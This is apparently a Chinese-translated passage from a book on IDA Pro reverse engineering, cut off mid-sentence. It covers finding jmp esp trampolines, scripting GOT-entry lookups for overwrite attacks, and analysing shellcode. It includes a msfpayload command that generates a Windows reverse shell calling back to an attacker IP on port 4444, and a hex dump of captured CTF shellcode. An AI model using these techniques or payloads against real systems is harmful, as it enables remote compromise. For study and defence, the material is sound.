
在保存的返回地址之外覆盖栈，此时栈指针就指向你的数据（这些数据应当是代码）。某个寄存器指向你的 shellcode，再加上一段通过跳转或调用该寄存器所指向位置来重定向执行的指令序列，这种组合被称为*蹦床*（trampoline）。

寻找这类指令序列的想法并不新鲜。在他那篇题为“Variations in Exploit Methods between Linux and Windows”的论文的附录 D 中，^12 David Litchfield 给出了一个名为 `getopcode.c` 的程序，用于在 Linux ELF 二进制文件中搜索有用的指令。沿着类似的思路，Metasploit^13 项目提供了它的 `msfscan` 工具，能够扫描 Windows PE 二进制文件以寻找有用的指令序列。只要给 IDA 机会，它在定位有趣的指令序列方面同样不逊于上述任何一种工具。

12. 参见 http://www.nccgroup.com/Libraries/Document_Downloads/Variations_in_Exploit_methods_between_Linux_and_Windows.sflb.aspx.

13. 参见 http://www.metasploit.com/.

作为示例，假设你想在某个特定的 x86 二进制文件中定位一条 `jmp esp` 指令。你可以使用 IDA 的文本搜索功能查找字符串 `jmp esp`，但只有当 `jmp` 与 `esp` 之间恰好有正确数量的空格时你才能找到它；而且无论如何你都很难找到，因为跳转到栈的写法很少被任何编译器使用。那么一开始又何必费心去搜索呢？答案在于，你真正关心的并不是反汇编文本 `jmp esp` 的出现，而是字节序列 `FF E4`，无论它位于何处。例如，下面这条指令中就嵌入了 `jmp esp`：

```
.text:080486CD B8 FF FF E4 34                mov eax, 34E4FFFFh
```

如果需要一个 `jmp esp`，可以使用虚拟地址 080486CFh。IDA 的二进制搜索（Search → Sequence of Bytes）功能才是快速定位这类字节序列的正确方法。在对已知字节序列进行精确匹配的二进制搜索时，请记得执行区分大小写的搜索，否则像 50 C3（push eax/ret）这样的字节序列会被 70 C3 匹配到（因为 50h 是大写字母 P，而 70h 是小写字母 p），而 70 C3 实际是一条相对偏移为 -61 字节的溢出跳转（jump with overflow）指令。二进制搜索可以使用 `FindBinary` 函数编写脚本，如下所示：

```
ea = FindBinary(MinEA(), SEARCH_DOWN | SEARCH_CASE, "FF E4");
```

该函数调用从数据库中的最低虚拟地址开始，以区分大小写的方式向下（朝更高地址方向）搜索 `jmp esp`（FF E4）。如果找到该序列，返回值是字节序列起始处的虚拟地址；如果未找到，返回值为 BADADDR (-1)。本书网站上提供了一个可自动搜索更多种类指令的脚本。使用该脚本，我们可以请求搜索将控制转移到 EDX 寄存器所指向位置的指令，并得到类似如下的结果：

```
Searching...
Found jmp edx (FF E2) at 0x80816e6
Found call edx (FF D2) at 0x8048138
Found 2 occurrences
```

这类便捷脚本既能节省大量时间，又能确保我们在数据库中搜索条目时不会遗漏所有可能的情况。

### 寻找有用的虚拟地址

我们要简要提到的最后一项是*IDA*在其反汇编中对虚拟地址的显示。我们知道 shellcode 最终会落入静态缓冲区（例如 *.data* 或 *.bss* 段）的情形，几乎总是比 shellcode 落在堆或栈中的情形更好，因为这样我们最终会得到一个已知的、固定的地址，可以把控制转移到那里。这通常可以省去 NOP 滑行（NOP slide）的需要，也省去寻找特殊指令序列的需要。

![](img/a98e6704ce72da5cb46ef4ee9cbdae9a_519_0.png)

一些漏洞利用之所以奏效，是因为攻击者能够把他们想要的任意数据写入他们选择的任意位置。在许多情况下，这可能仅限于 4 字节的覆盖，但这一数量往往被证明是足够的。当可以进行 4 字节覆盖时，一种做法是用我们 shellcode 的地址覆盖某个函数指针。大多数 ELF 二进制文件所使用的动态链接过程会利用一张称为*全局偏移表（GOT）*的函数指针表来存储动态链接库函数的地址。当其中某个表项可以被覆盖时，就有可能劫持一次函数调用，把该调用重定向到攻击者选定的位置。在这类情况下，攻击者典型的活动顺序是：先把 shellcode 布置在一个已知位置，然后覆盖被利用程序接下来要调用的库函数所对应的 GOT 表项。当该库函数被调用时，控制就会被转移到攻击者的 shellcode。

GOT 表项的地址在 IDA 中很容易找到：滚动到 GOT 段，浏览查找你想覆盖其表项的那个函数即可。不过，为了尽可能实现自动化，下面的 Python 脚本可以快速报告给定函数调用将使用的 GOT 表项的地址：

```
ea = ScreenEA()
dref = ea
for xref in XrefsFrom(ea, 0):
❶    if xref.type == fl_CN and SegName(xref.to) == ".plt":
❷        for dref in DataRefsFrom(xref.to):
            Message("GOT entry for %s is at 0x%08x\n" %
                    (GetFunctionName(xref.to), dref))
            break
if ea == dref:
    Message("Sorry this does not appear to be a library function call\n")
```

执行该脚本的方法是：把光标放在任意一处对库函数的调用上（比如下面这处），然后调用脚本。

```
.text:080513A8              call    __memset
```

该脚本的工作原理是沿着交叉引用向前遍历，直到到达 GOT。检索到的第一个交叉引用❶会被测试，以确保它是一个调用引用，并且引用的是 ELF 过程链接表（.plt）。PLT 表项中包含的代码会读取某个 GOT 表项，并把控制转移到该 GOT 表项中所指定的地址。检索到的第二个交叉引用❷会获取从 PLT 中读取数据的位置的地址，而这个地址就是相关 GOT 表项的地址。在示例二进制文件上，对前面那处 __memset 调用执行该脚本，输出如下：

```
GOT entry for __memset is at 0x080618d8
```

如果我们打算通过劫持对 memset 的调用来控制程序，那么这段输出恰好提供了我们所需要的信息，即我们需要用 shellcode 的地址覆盖地址 0x080618d8 处的内容。

## 分析 Shellcode

到目前为止，本章一直聚焦于把 IDA 用作进攻性工具。在结束之前，不妨至少给出一个把 IDA 用作防御性工具的用途。与任何其他二进制代码一样，要确定 shellcode 做了什么，只有一种办法，那就是反汇编它。当然，首要前提是先弄到一些 shellcode。如果你是好奇心强的人，一直想知道 Metasploit 的载荷是如何工作的，那么你可以直接用 Metasploit 生成一个原始（raw）形式的载荷，然后反汇编得到的这团二进制数据。

下面的 Metasploit 命令会生成一个载荷，它回连到攻击者计算机的 4444 端口，并在目标 Windows 计算机上给攻击者一个 shell：

```
# ./msfpayload windows/shell_reverse_tcp LHOST=192.168.15.20 R > w32_reverse_4444
```

生成的文件以原始二进制形式包含所请求的载荷。该文件可以在 IDA 中打开（以二进制形式打开，因为它没有特定的格式），并通过把显示的字节转换为代码来获得反汇编结果。

shellcode 出现的另一个地方是网络数据包捕获。要确切缩小范围、判断哪些数据包包含 shellcode 可能是一项挑战，你不妨去查阅大量网络安全书籍中的任何一本，它们会很乐意告诉你如何找出所有那些讨厌的数据包。现在来看在 DEFCON 18 的 Capture the Flag 网络上观察到的一次攻击中重组后的客户端数据流：

```
00000000  AD 02 0E 08  01 00 00 00  47 43 4E 93  43 4B 91 90  ........GCN.K..
00000010  92 47 4E 96  96 46 4A 43  4A 3F 99 41  40 49 48 43  .GN..FJCJ?.A@IHC
00000020  4A 4E 4B 43  42 49 93 48  4A 41 47 46  46 46 43 90  JNKCBIAGFFFCF.
00000030  4E 46 97 4A  43 90 42 91  46 90 4E 97  42 48 41 48  NF.JC.B.F.N.BHAH
00000040  97 93 48 97  93 42 40 48  99 4A 6A 02  58 CD 80 09  ..H..B@H.J..X...
00000050  02 75 06 6A  01 58 CD 80  33 C0 40 8B  2E 0B 3E 31  .u.j.X..3.@..>1
00000060  52 89 6E 52  52 B2 80 52  82 04 52 56  52 56 52 66  R.nRR..R..RV.RVRf
00000070  FF 46 E8 6A  1D 58 CD 80  81 3E 48 41  43 4B 75 EF  .F.j.X..>HACKu.
00000080  5A 5F 6A 02  59 6A 5A 58  99 51 57 51  CD 80 49 79  Z_j.YjZX.QWQ..Iy
00000090  F4 52 68 2F  2F 73 68 68  2F 62 69 6E  89 E3 50 54  .Rh//shh/bin..PT
000000A0  53 53 50 3B  CD 80 41 41  49 47 41 93  97 97 48 48  SSP;..AAIGA...HH
```

这段转储显然混合了 ASCII 数据和二进制数据，根据与这一特定网络连接相关的其他数据，可以假定其中的二进制数据就是 shellcode。Wireshark^14 之类的包分析工具通常具备把 TCP 会话内容直接提取到文件中的能力。以 Wireshark 为例，一旦找到你感兴趣的 TCP 会话，就可以使用 `Follow TCP Stream` 命令，然后把原始流内容保存到文件中。生成的文件随后可以加载到 IDA 中（使用 IDA 的二进制加载器）并进一步分析。网络攻击会话中往往混合着 shellcode 和应用层内容。为了正确反汇编 shellcode，你必须准确定位攻击者载荷的第一个字节。完成这项工作的难度会因攻击不同、协议不同而有所差异。在某些情况下，长长的 NOP 滑行会很明显（对于 x86 攻击就是一长串 0x90），而在另一些情况下（比如当前这个例子），定位 NOP、进而定位 shellcode 可能就不那么明显了。例如，前面的十六进制转储实际上就包含一段 NOP 滑行；不过，它用的不是真正的 x86 NOP，而是一段随机生成的

14. 参见 http://www.wireshark.org/.
